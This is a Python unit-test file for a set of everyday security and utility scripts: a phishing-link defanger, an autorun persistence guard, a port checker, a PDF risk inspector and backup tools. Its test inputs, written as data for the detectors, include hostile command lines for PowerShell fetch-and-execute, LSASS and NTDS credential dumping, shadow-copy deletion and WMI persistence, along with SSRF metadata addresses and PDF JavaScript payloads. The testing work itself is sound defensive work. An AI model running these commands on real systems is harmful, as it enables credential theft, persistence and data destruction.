"""Zero-network unit tests for everyday-dev-tools."""

import importlib.util
import py_compile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent


def _load_script(filename: str):
    path = ROOT / filename
    spec = importlib.util.spec_from_file_location(path.stem, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_all_scripts_compile_cleanly():
    py_files = sorted(ROOT.glob("*.py"))
    assert len(py_files) >= 10
    for py_file in py_files:
        py_compile.compile(str(py_file), doraise=True)


def test_phishing_link_defanger_flags_and_defangs():
    mod = _load_script("02_phishing_link_defanger.py")
    res = mod.analyze_and_defang_url("http://login-verify-bank.example.com@192.168.1.1/pay")
    assert "hxxp://" in res["defanged"]
    assert "[.]" in res["defanged"]
    assert "[at]" in res["defanged"]
    assert res["risk_level"] == "SUSPICIOUS / HIGH"
    assert len(res["suspicious_flags"]) >= 2

    safe = mod.analyze_and_defang_url("https://example.org/docs")
    assert safe["risk_level"] == "LOW / NEUTRAL"

    spoofed = mod.analyze_and_defang_url("http://login-verify.google-check.evil.com/auth")
    assert spoofed["risk_level"] == "SUSPICIOUS / HIGH"

    trusted = mod.analyze_and_defang_url("https://accounts.google.com/login")
    assert trusted["risk_level"] == "LOW / NEUTRAL"


def test_password_entropy_auditor_and_generator():
    mod = _load_script("09_password_entropy_auditor.py")
    assert mod.calculate_entropy("") == 0.0
    assert mod.calculate_entropy("aaaa") == 0.0
    strong = mod.generate_secure_password(16)
    assert len(strong) == 16
    assert mod.calculate_entropy(strong) > 40.0

    import pytest
    with pytest.raises(ValueError):
        mod.generate_secure_password(3)


def test_main_menu_cli_list_json_under_cp1252():
    import os
    import subprocess
    import sys
    import json

    env = dict(os.environ)
    env["PYTHONIOENCODING"] = "cp1252"
    res = subprocess.run(
        [sys.executable, str(ROOT / "main_menu.py"), "--list", "--json"],
        cwd=ROOT,
        env=env,
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        timeout=15,
    )
    assert res.returncode == 0, res.stderr
    data = json.loads(res.stdout)
    assert len(data) == 10


def test_csv_deduper_preserves_multiline_and_validates_column(tmp_path):
    import csv
    import pytest

    mod = _load_script("07_csv_excel_deduper.py")
    src = tmp_path / "leads.csv"
    out = tmp_path / "clean.csv"
    src.write_text(
        'Name, Email \n"Alice","alice@example.com"\n"Alice Two","ALICE@example.com"\n"Bob\nLine2","bob@example.com"\n',
        encoding="utf-8",
    )
    stats = mod.clean_csv(str(src), str(out), key_column="email")
    assert stats["total_rows"] == 3
    assert stats["duplicates_removed"] == 1
    assert stats["clean_rows"] == 2
    with open(out, encoding="utf-8-sig", newline="") as f:
        rows = list(csv.reader(f))
    assert rows[2][0].replace("\r\n", "\n") == "Bob\nLine2"

    with pytest.raises(ValueError):
        mod.clean_csv(str(src), str(out), key_column="missing_col")


def test_port_pulse_checker_concurrent_local_socket():
    import socket
    mod = _load_script("06_port_pulse_checker.py")
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as srv:
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        open_port = srv.getsockname()[1]
        closed_probe = open_port + 1 if open_port < 65000 else open_port - 1
        open_list = mod.scan_host("127.0.0.1", ports={open_port: "TestOpen", closed_probe: "TestClosed"}, timeout=0.4)
    assert (open_port, "TestOpen") in open_list


def test_phishing_defanger_handles_mixed_case_scheme():
    mod = _load_script("02_phishing_link_defanger.py")
    res = mod.analyze_and_defang_url("Https://Evil.Example.com/login")
    assert res["defanged"].startswith("hxxps://")
    res_http = mod.analyze_and_defang_url("HTTP://Evil.Example.com/a")
    assert res_http["defanged"].startswith("hxxp://")


def test_smart_folder_sorter_never_overwrites_collisions(tmp_path):
    mod = _load_script("03_smart_folder_sorter.py")
    docs = tmp_path / "Documents"
    docs.mkdir()
    (docs / "report.pdf").write_text("v1", encoding="utf-8")
    (docs / "report_copy1.pdf").write_text("v2", encoding="utf-8")
    (tmp_path / "report.pdf").write_text("v3", encoding="utf-8")
    (tmp_path / "pic.png").write_bytes(b"PNG")

    stats = mod.organize_folder(str(tmp_path), dry_run=False)
    assert stats["moved"] == 2
    assert (docs / "report.pdf").read_text(encoding="utf-8") == "v1"
    assert (docs / "report_copy1.pdf").read_text(encoding="utf-8") == "v2"
    assert (docs / "report_copy2.pdf").read_text(encoding="utf-8") == "v3"
    assert (tmp_path / "Images" / "pic.png").exists()


def test_autorun_persistence_guard_flags_suspicious_entries():
    mod = _load_script("08_autorun_persistence_guard.py")
    flags = mod.flag_suspicious_autorun(r"powershell.exe -WindowStyle Hidden -Enc ABC -ExecutionPolicy Bypass")
    assert "encoded_or_bypass_powershell" in flags

    temp_flags = mod.flag_suspicious_autorun(r"C:\Users\Public\Temp\drop.exe")
    assert "temp_or_public_path" in temp_flags

    assert mod.flag_suspicious_autorun(r"C:\Program Files\App\launcher.exe") == []


def test_smart_file_backup_differential_and_nested_guard(tmp_path):
    mod = _load_script("10_smart_file_backup.py")
    src = tmp_path / "src"
    src.mkdir()
    (src / "a.txt").write_text("hello", encoding="utf-8")
    nested_backup = src / "backup_inside"

    # First run copies a.txt and prunes backup_inside without infinite recursion
    s1 = mod.run_backup(str(src), str(nested_backup))
    assert s1["copied"] == 1
    assert s1["skipped"] == 0
    assert s1["verified_failed"] == 0
    assert (nested_backup / "a.txt").read_text(encoding="utf-8") == "hello"

    # Second run skips unchanged a.txt
    s2 = mod.run_backup(str(src), str(nested_backup))
    assert s2["copied"] == 0
    assert s2["skipped"] == 1


def test_phishing_defanger_shortener_tld_and_batch_file(tmp_path):
    mod = _load_script("02_phishing_link_defanger.py")
    r1 = mod.analyze_and_defang_url("https://bit.ly/3xTest")
    assert any("shortener" in f.lower() for f in r1["suspicious_flags"])
    r2 = mod.analyze_and_defang_url("https://promo.tk/login")
    assert any("tld" in f.lower() for f in r2["suspicious_flags"])

    urls_file = tmp_path / "urls.txt"
    urls_file.write_text("# comment\nhttps://bit.ly/abc\nhttps://example.com\n", encoding="utf-8")
    batch = mod.defang_file(str(urls_file))
    assert len(batch) == 2
    assert batch[0]["defanged"].startswith("hxxps://bit[.]ly/")



def test_password_entropy_auditor_detects_weak_patterns():
    mod = _load_script("09_password_entropy_auditor.py")
    weak = mod.evaluate_password("Admin123456!")
    assert weak["weak_patterns"]
    assert "WEAK" in weak["rating"]
    strong_pwd = mod.generate_secure_password(20)
    assert len(strong_pwd) == 20
    assert mod.calculate_entropy(strong_pwd) > 60


def test_dns_benchmark_concurrent_local_socket():
    import socket
    mod = _load_script("04_fastest_dns_benchmark.py")
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as srv:
        srv.bind(("127.0.0.1", 0))
        srv.listen(4)
        open_port = srv.getsockname()[1]
        closed_port = open_port + 1 if open_port < 65000 else open_port - 1
        res = mod.benchmark_servers([("LocalOpen", "127.0.0.1")], port=open_port, runs=1, timeout=0.5)
        res_closed = mod.benchmark_servers([("LocalClosed", "127.0.0.1")], port=closed_port, runs=1, timeout=0.2)
    assert res[0]["reachable"] is True
    assert res[0]["latency_ms"] < 9000.0
    assert res_closed[0]["reachable"] is False


def test_autorun_persistence_guard_lolbins_and_startup_folder(tmp_path):
    mod = _load_script("08_autorun_persistence_guard.py")
    assert "certutil_or_bitsadmin_download" in mod.flag_suspicious_autorun(
        "certutil.exe -urlcache -split -f http://example.com/a.exe"
    )
    assert "remote_unc_or_http_exec" in mod.flag_suspicious_autorun(r"\\198.51.100.10\share\run.bat")

    startup_dir = tmp_path / "Startup"
    startup_dir.mkdir()
    (startup_dir / "desktop.ini").write_text("[.ShellClassInfo]", encoding="utf-8")
    (startup_dir / "agent.lnk").write_text("shortcut", encoding="utf-8")
    found = mod.scan_startup_folder(str(startup_dir))
    assert len(found) == 1
    assert found[0]["Name"] == "agent.lnk"


def test_port_pulse_parse_spec_and_latency():
    import socket
    mod = _load_script("06_port_pulse_checker.py")
    parsed = mod.parse_port_spec("80,443,8000-8002")
    assert set(parsed.keys()) == {80, 443, 8000, 8001, 8002}
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as srv:
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        p = srv.getsockname()[1]
        lat = mod.check_port_latency("127.0.0.1", p, timeout=0.5)
    assert lat is not None and lat >= 0.0


def test_pdf_extractor_handles_flatedecode_and_metadata(tmp_path):
    import zlib
    mod = _load_script("05_pdf_text_extractor_merger.py")
    compressed = zlib.compress(b"BT (Hello Compressed PDF) Tj ET")
    fake_pdf = (
        b"%PDF-1.4\n1 0 obj << /Type /Page >> endobj\n"
        b"2 0 obj << /Filter /FlateDecode >>\nstream\n"
        + compressed
        + b"\nendstream\nendobj\n%%EOF"
    )
    pdf_path = tmp_path / "sample.pdf"
    pdf_path.write_bytes(fake_pdf)

    txt = mod.extract_text_simple(str(pdf_path))
    assert "Hello Compressed PDF" in txt
    meta = mod.inspect_pdf_metadata(str(pdf_path))
    assert meta["estimated_pages"] == 1
    assert meta["stream_count"] == 1


def test_win_turbo_cleaner_dry_run_and_age_filter(tmp_path):
    import os
    import time
    mod = _load_script("01_win_turbo_cleaner.py")
    old_f = tmp_path / "old.tmp"
    new_f = tmp_path / "new.tmp"
    old_f.write_bytes(b"x" * 2048)
    new_f.write_bytes(b"y" * 2048)
    old_ts = time.time() - (3 * 86400)
    os.utime(old_f, (old_ts, old_ts))

    preview = mod.clean_directory(str(tmp_path), dry_run=True, older_than_days=1)
    assert preview["dry_run"] is True
    assert preview["items_matched"] == 1
    assert old_f.exists() and new_f.exists()

    actual = mod.clean_directory(str(tmp_path), dry_run=False, older_than_days=1)
    assert actual["items_matched"] == 1
    assert not old_f.exists() and new_f.exists()


def test_excel_deduper_removes_duplicates(tmp_path):
    import pytest
    openpyxl = pytest.importorskip("openpyxl")
    mod = _load_script("07_csv_excel_deduper.py")
    src = tmp_path / "leads.xlsx"
    out = tmp_path / "clean.xlsx"

    wb = openpyxl.Workbook()
    ws = wb.active
    ws.append(["Name", "Email"])
    ws.append(["Alice", "alice@example.com"])
    ws.append(["Alice 2", "ALICE@example.com"])
    ws.append(["Bob", "bob@example.com"])
    wb.save(src)

    stats = mod.clean_tabular(str(src), str(out), key_column="email")
    assert stats["total_rows"] == 3
    assert stats["duplicates_removed"] == 1
    assert stats["clean_rows"] == 2
    assert out.is_file()


def test_main_menu_check_tools_health():
    mod = _load_script("main_menu.py")
    health = mod.check_tools_health()
    assert len(health) == 10
    assert all(item["ok"] is True for item in health)


def test_smart_folder_sorter_undo_restores_files(tmp_path):
    mod = _load_script("03_smart_folder_sorter.py")
    (tmp_path / "doc.pdf").write_text("pdf", encoding="utf-8")
    (tmp_path / "img.png").write_text("png", encoding="utf-8")
    res = mod.organize_folder(str(tmp_path), dry_run=False)
    assert res["moved"] == 2
    assert (tmp_path / "Documents" / "doc.pdf").is_file()

    undo_res = mod.undo_sort(str(tmp_path))
    assert undo_res["restored"] == 2
    assert (tmp_path / "doc.pdf").is_file()
    assert (tmp_path / "img.png").is_file()


def test_smart_file_backup_dry_run_exclude_and_verify(tmp_path):
    mod = _load_script("10_smart_file_backup.py")
    src = tmp_path / "src"
    dst = tmp_path / "dst"
    src.mkdir()
    (src / "keep.txt").write_text("hello", encoding="utf-8")
    (src / "skip.tmp").write_text("temp", encoding="utf-8")
    cache_dir = src / "__pycache__"
    cache_dir.mkdir()
    (cache_dir / "mod.pyc").write_bytes(b"123")

    preview = mod.run_backup(str(src), str(dst), dry_run=True, exclude=("*.tmp", "__pycache__"), quiet=True)
    assert preview["dry_run"] is True
    assert preview["copied"] == 1
    assert preview["files"] == ["keep.txt"]
    assert not dst.exists()

    actual = mod.run_backup(str(src), str(dst), dry_run=False, exclude=("*.tmp", "__pycache__"), quiet=True)
    assert actual["copied"] == 1
    assert (dst / "keep.txt").is_file()
    assert not (dst / "skip.tmp").exists()
    assert not (dst / "__pycache__").exists()

    audit_ok = mod.verify_backup(str(src), str(dst), exclude=("*.tmp", "__pycache__"), quiet=True)
    assert audit_ok["ok"] is True
    assert audit_ok["matched"] == 1

    (dst / "keep.txt").write_text("tampered", encoding="utf-8")
    audit_bad = mod.verify_backup(str(src), str(dst), exclude=("*.tmp", "__pycache__"), quiet=True)
    assert audit_bad["ok"] is False
    assert audit_bad["mismatched"] == ["keep.txt"]


def test_port_pulse_checker_range_fix_risk_and_clean_json_privacy(tmp_path):
    import json
    import socket
    import subprocess
    import sys
    import threading

    mod = _load_script("06_port_pulse_checker.py")
    assert list(mod.parse_port_spec("8002-8000,3389").keys()) == [8000, 8001, 8002, 3389]
    assert mod.classify_port_risk(3389)[0] == "HIGH"
    assert mod.classify_port_risk(3306)[0] == "MEDIUM"
    assert mod.classify_port_risk(443)[0] == "INFO"

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as srv:
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        port = srv.getsockname()[1]

        def serve():
            try:
                conn, _ = srv.accept()
                with conn:
                    conn.sendall(b"220 mail.local ESMTP 198.51.100.77\r\n")
            except OSError:
                pass

        t = threading.Thread(target=serve, daemon=True)
        t.start()
        out_file = tmp_path / "port_report.json"
        proc = subprocess.run(
            [
                sys.executable,
                str(ROOT / "06_port_pulse_checker.py"),
                "127.0.0.1",
                "--ports",
                str(port),
                "--banner",
                "--json",
                "--out",
                str(out_file),
            ],
            cwd=str(ROOT),
            capture_output=True,
            text=True,
            encoding="utf-8",
            timeout=10,
        )
        t.join(timeout=2.0)

    assert proc.returncode == 0
    # Clean --json stdout must parse directly with zero ASCII headers mixed in
    payload = json.loads(proc.stdout)
    assert payload["open_count"] == 1
    open_item = payload["open_ports"][0]
    assert open_item["port"] == port
    assert isinstance(open_item["latency_ms"], float)
    assert "198.51.100.77" not in open_item["banner"]
    assert "[REDACTED-IP]" in open_item["banner"]
    assert out_file.is_file()


def test_phishing_defanger_path_at_open_redirect_msdt_and_ip_scrub():
    mod = _load_script("02_phishing_link_defanger.py")
    # @ in path must not falsely trigger authority '@' flag
    social = mod.analyze_and_defang_url("https://example.org/@abdelrahman/post")
    assert social["risk_level"] == "LOW / NEUTRAL"

    # Credentials, public IP, open redirect, and .zip TLD
    phish = mod.analyze_and_defang_url("https://user:TopSecretPW@203.0.113.45/login?redirect=https://evil.zip")
    assert "TopSecretPW" not in phish["original"]
    assert "TopSecretPW" not in phish["defanged"]
    assert "203.0.113.45" not in phish["original"]
    assert "[REDACTED-SECRET]" in phish["defanged"]
    assert "[REDACTED-IP]" in phish["defanged"]
    assert any("open-redirect" in f.lower() for f in phish["suspicious_flags"])

    # Dangerous execution scheme
    msdt = mod.analyze_and_defang_url("ms-msdt:/id")
    assert msdt["risk_level"] == "SUSPICIOUS / HIGH"
    assert "[BLOCKED-SCHEME:ms-msdt]" in msdt["defanged"]


def test_autorun_guard_lolbin_iex_and_public_ip_redaction():
    mod = _load_script("08_autorun_persistence_guard.py")
    flags = mod.flag_suspicious_autorun(r"pwsh.exe -Command Invoke-Expression C:\ProgramData\update.hta")
    assert "encoded_or_bypass_powershell" in flags
    assert "temp_or_public_path" in flags
    assert "script_host_persistence" in flags

    clean_cmd = mod._sanitize_command("https://admin:Secret99@198.51.100.44/c2.ps1 127.0.0.1")
    assert "Secret99" not in clean_cmd
    assert "198.51.100.44" not in clean_cmd
    assert "[REDACTED-SECRET]" in clean_cmd
    assert "[REDACTED-IP]" in clean_cmd
    assert "127.0.0.1" in clean_cmd


def test_phishing_token_scrub_and_autorun_modern_persistence():
    phish_mod = _load_script("02_phishing_link_defanger.py")
    tok_url = phish_mod.analyze_and_defang_url(
        "https://ghp_SingleSecretToken123456@example.zip/auth?key=AIzaSyDummyKey1234567890"
    )
    assert "ghp_SingleSecretToken123456" not in tok_url["defanged"]
    assert "AIzaSyDummyKey1234567890" not in tok_url["original"]
    assert "[REDACTED-SECRET]" in tok_url["defanged"]
    assert phish_mod.analyze_and_defang_url("ms-appinstaller:?source=https://evil.com")["risk_level"] == "SUSPICIOUS / HIGH"

    auto_mod = _load_script("08_autorun_persistence_guard.py")
    lol_flags = auto_mod.flag_suspicious_autorun(
        r"pwsh -c irm https://8.8.8.8/p.ps1 | iex; schtasks /create /tn Upd /tr calc.exe"
    )
    assert "encoded_or_bypass_powershell" in lol_flags
    assert "registry_or_schtask_chaining" in lol_flags

    scrubbed = auto_mod._sanitize_command(
        r"Bearer github_pat_1234567890abcdef1234 C:\Users\abdelrahman\run.ps1 C:\Users\Public\ok.bat"
    )
    assert "github_pat_1234567890abcdef1234" not in scrubbed
    assert r"C:\Users\[REDACTED-USER]\run.ps1" in scrubbed
    assert r"C:\Users\Public\ok.bat" in scrubbed
    assert auto_mod._sanitize_command(scrubbed) == scrubbed


def test_smart_backup_reparse_guard_and_atomic_verify(tmp_path):
    import os
    mod = _load_script("10_smart_file_backup.py")
    src = tmp_path / "src"
    dst = tmp_path / "dst"
    src.mkdir()
    (src / "notes.txt").write_text("arabic note: مرحبا", encoding="utf-8")

    # Simulate a reparse directory / file via monkeypatch
    orig_reparse = mod._is_reparse_or_symlink
    (src / "junction_dir").mkdir()
    (src / "junction_dir" / "secret.txt").write_text("skip", encoding="utf-8")

    original = mod._is_reparse_or_symlink
    mod._is_reparse_or_symlink = lambda p: os.path.basename(p) == "junction_dir" or original(p)
    try:
        res = mod.run_backup(str(src), str(dst), quiet=True)
        assert res["copied"] == 1
        assert res["reparse_skipped"] == 1
        assert not (dst / "junction_dir").exists()

        ver = mod.verify_backup(str(src), str(dst), quiet=True)
        assert ver["ok"] is True
        assert ver["matched"] == 1
    finally:
        mod._is_reparse_or_symlink = orig_reparse


def test_folder_sorter_clean_json_and_undo_path_containment(tmp_path):
    import json
    import subprocess
    import sys
    mod = _load_script("03_smart_folder_sorter.py")
    folder = tmp_path / "messy"
    outside = tmp_path / "outside.txt"
    folder.mkdir()
    (folder / "doc.pdf").write_bytes(b"%PDF-1.4")
    outside.write_text("safe outside", encoding="utf-8")

    proc = subprocess.run(
        [sys.executable, str(ROOT / "03_smart_folder_sorter.py"), str(folder), "--json"],
        cwd=str(ROOT),
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert proc.returncode == 0
    payload = json.loads(proc.stdout)
    assert payload["moved"] == 1
    assert (folder / "Documents" / "doc.pdf").is_file()

    # Inject an unsafe path-traversal entry into .sort_manifest.json
    manifest_path = folder / ".sort_manifest.json"
    entries = json.loads(manifest_path.read_text(encoding="utf-8"))
    entries.append({"src": str(outside), "dest": str(folder / "Documents" / "doc.pdf")})
    entries.append({"src": str(tmp_path / "escaped.txt"), "dest": str(outside)})
    manifest_path.write_text(json.dumps(entries), encoding="utf-8")

    undo_res = mod.undo_sort(str(folder))
    assert undo_res["skipped_unsafe"] == 2
    assert undo_res["restored"] == 1
    assert outside.read_text(encoding="utf-8") == "safe outside"
    assert not (tmp_path / "escaped.txt").exists()


def test_pdf_toolkit_risk_indicators_and_no_dynamic_import(tmp_path):
    import ast
    pdf_src = (ROOT / "05_pdf_text_extractor_merger.py").read_text(encoding="utf-8")
    tree = ast.parse(pdf_src)
    assert not any(isinstance(n, ast.Name) and n.id == "__import__" for n in ast.walk(tree))

    mod = _load_script("05_pdf_text_extractor_merger.py")
    risky_pdf = tmp_path / "risky.pdf"
    risky_pdf.write_bytes(
        b"%PDF-1.4\n1 0 obj<</Type/Page>>endobj\n"
        b"2 0 obj<</OpenAction<</S/JavaScript/JS(app.alert(1))>>>>endobj\n%%EOF"
    )
    info = mod.inspect_pdf_metadata(str(risky_pdf))
    assert info["is_clean"] is False
    assert "javascript_action" in info["risk_indicators"]
    assert "open_action" in info["risk_indicators"]


def test_autorun_lsass_defender_tamper_ipv6_and_phishing_ipv6_kv():
    auto = _load_script("08_autorun_persistence_guard.py")
    assert "lsass_or_credential_dump" in auto.flag_suspicious_autorun(r"procdump64.exe -ma lsass.exe C:\Users\Public\l.dmp")
    assert "defender_or_shadow_tamper" in auto.flag_suspicious_autorun("vssadmin.exe delete shadows /all /quiet")

    raw_cmd = (
        'path=C:/Users/abdelrahman/run.ps1 pub=C:/Users/All Users/cfg.ini '
        'Proxy-Authorization: Basic dXNlcjpwYXNz Authorization: rawtok444 '
        'password="qSec!" ghs_serviceToken1234 github_pat_1234567890abcd '
        'Basic docs explain Token bucket limits '
        'dst=2001:4860:4860::8888 local=::1'
    )
    scrubbed = auto._sanitize_command(raw_cmd)
    assert auto._sanitize_command(scrubbed) == scrubbed
    assert "C:/Users/[REDACTED-USER]/run.ps1" in scrubbed
    assert "C:/Users/All Users/cfg.ini" in scrubbed
    assert "Proxy-Authorization: Basic [REDACTED-SECRET]" in scrubbed
    assert "Authorization: [REDACTED-SECRET]" in scrubbed
    assert 'password="[REDACTED-SECRET]"' in scrubbed
    assert "ghs_serviceToken1234" not in scrubbed
    assert "github_pat_1234567890abcd" not in scrubbed
    assert "Basic docs explain Token bucket limits" in scrubbed
    assert "2001:4860:4860::8888" not in scrubbed
    assert "[REDACTED-IP]" in scrubbed
    assert "local=::1" in scrubbed

    phish = _load_script("02_phishing_link_defanger.py")
    res = phish.analyze_and_defang_url("https://[::ffff:198.51.100.42]/login?access_token=tok_secret99&gho_testtoken1234=1")
    assert "Host is a raw IP address instead of domain name" in res["suspicious_flags"]
    assert "198.51.100.42" not in res["original"]
    assert "[REDACTED-IP]" in res["original"]
    assert "tok_secret99" not in res["original"]
    assert "gho_testtoken1234" not in res["original"]


def test_cycle203_ssrf_port_checker_crlf_phishing_wmi_and_linux_home(monkeypatch):
    import socket
    import pytest

    port_mod = _load_script("06_port_pulse_checker.py")
    assert "2001:4860:4860::8888" not in port_mod.redact_public_ips("peer=2001:4860:4860::8888")
    assert "[REDACTED-IP]" in port_mod.redact_public_ips("peer=2001:4860:4860::8888")
    assert "0.0.0.0" in port_mod.redact_public_ips("bind=0.0.0.0")
    assert "::" in port_mod.redact_public_ips("bind6=::")

    for bad in ("169.254.169.254", "[fd00:ec2::254]", "0.0.0.0", "metadata.google.internal", "svc.onion", "host\r\nBad"):
        with pytest.raises(ValueError):
            port_mod.probe_ports_detailed(bad, ports={80: "HTTP"}, timeout=0.2)
        with pytest.raises(ValueError):
            port_mod.check_port_latency(bad, 80, timeout=0.2)

    monkeypatch.setattr(
        port_mod.socket,
        "getaddrinfo",
        lambda host, port, *a, **kw: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("169.254.169.254", 0))],
    )
    with pytest.raises(ValueError, match="Blocked"):
        port_mod.probe_ports_detailed("rebind.example.org", ports={80: "HTTP"}, timeout=0.2)
    monkeypatch.undo()

    phish = _load_script("02_phishing_link_defanger.py")
    crlf_res = phish.analyze_and_defang_url("https://example.com/%0d%0aSet-Cookie:a=1?refresh_token=rt_sec&log=/home/abdelrahman/x&bind=0.0.0.0")
    assert any("CRLF" in f for f in crlf_res["suspicious_flags"])
    assert "rt_sec" not in crlf_res["original"]
    assert "abdelrahman" not in crlf_res["original"]
    assert "0.0.0.0" in crlf_res["original"]

    auto = _load_script("08_autorun_persistence_guard.py")
    assert "wmi_persistence" in auto.flag_suspicious_autorun("New-CimInstance __FilterToConsumerBinding CommandLineEventConsumer")
    assert "defender_or_shadow_tamper" in auto.flag_suspicious_autorun("wevtutil cl Security & netsh advfirewall set allprofiles state off")
    assert "lsass_or_credential_dump" in auto.flag_suspicious_autorun("ntdsutil.exe 'ac i ntds' ifm create full /home/abdelrahman/ntds")
    clean_cmd = auto._sanitize_command("home=/home/abdelrahman/x refresh_token=rt1 secret_key=sk1")
    assert auto._sanitize_command(clean_cmd) == clean_cmd
    assert "/home/[REDACTED-USER]/x" in clean_cmd
    assert "abdelrahman" not in clean_cmd
    assert "rt1" not in clean_cmd and "sk1" not in clean_cmd


def test_cycle224_cleaner_reparse_pdf_uri_merge_password_bounds_and_backup_nesting(tmp_path, monkeypatch):
    import json
    import pytest

    # 1. 01_win_turbo_cleaner: top-level reparse guard + bool days handling + user-path redaction
    cleaner = _load_script("01_win_turbo_cleaner.py")
    monkeypatch.setattr(cleaner, "_is_reparse_point", lambda p: p == str(tmp_path))
    assert cleaner.get_dir_size_mb(str(tmp_path)) == 0.0
    assert cleaner.clean_directory(str(tmp_path), dry_run=False, older_than_days=True)["items_matched"] == 0
    monkeypatch.undo()
    assert r"C:\Users\[REDACTED-USER]\Temp" == cleaner._scrub_user_path(r"C:\Users\abdelrahman\Temp")
    assert "/home/[REDACTED-USER]/cache" == cleaner._scrub_user_path("/home/abdelrahman/cache")

    # 2. 05_pdf_text_extractor_merger: percent-encoded dangerous URIs, IMDS URIs, XFA/GoToR, scrubbed path, overwrite guard
    pdf_mod = _load_script("05_pdf_text_extractor_merger.py")
    bad_pdf = tmp_path / "uri_imds.pdf"
    bad_pdf.write_bytes(
        b"%PDF-1.4\n1 0 obj<</Type/Page/AA<</O<</S/GoToR>>>>>>endobj\n"
        b"2 0 obj<</S/URI/URI(java%00script:%61lert(1))>>endobj\n"
        b"3 0 obj<</S/URI/URI(http://169.254.169.254/latest/meta-data/)>>endobj\n%%EOF"
    )
    info = pdf_mod.inspect_pdf_metadata(str(bad_pdf))
    assert info["is_clean"] is False
    assert "remote_goto" in info["risk_indicators"]
    assert "dangerous_uri" in info["risk_indicators"]
    assert "metadata_uri" in info["risk_indicators"]

    with pytest.raises(FileNotFoundError, match=r"\[REDACTED-USER\]"):
        pdf_mod.inspect_pdf_metadata(r"C:\Users\abdelrahman\missing_doc.pdf")
    with pytest.raises(ValueError, match="overwrite an active input PDF"):
        pdf_mod.merge_pdfs([str(bad_pdf)], str(bad_pdf))

    # 3. 09_password_entropy_auditor: reversed keyboard sequences & strict bounds (bool / >256)
    pwd_mod = _load_script("09_password_entropy_auditor.py")
    assert any("9876" in w for w in pwd_mod.detect_weak_patterns("My9876Secret!"))
    for invalid_len in (True, 3, 512):
        with pytest.raises(ValueError):
            pwd_mod.generate_secure_password(invalid_len)

    # 4. 10_smart_file_backup: blocks src inside backup_dir + empty-hash safety + verify fail exit code 1
    bak_mod = _load_script("10_smart_file_backup.py")
    bak_root = tmp_path / "backups"
    nested_src = bak_root / "proj"
    nested_src.mkdir(parents=True)
    with pytest.raises(ValueError, match="reside inside the backup directory"):
        bak_mod.run_backup(str(nested_src), str(bak_root), quiet=True)

    src_ok = tmp_path / "src_ok"
    src_ok.mkdir()
    (src_ok / "a.txt").write_text("v1", encoding="utf-8")
    dst_empty = tmp_path / "dst_missing"
    dst_empty.mkdir()
    assert bak_mod.main([str(src_ok), str(dst_empty), "--verify", "--json"]) == 1




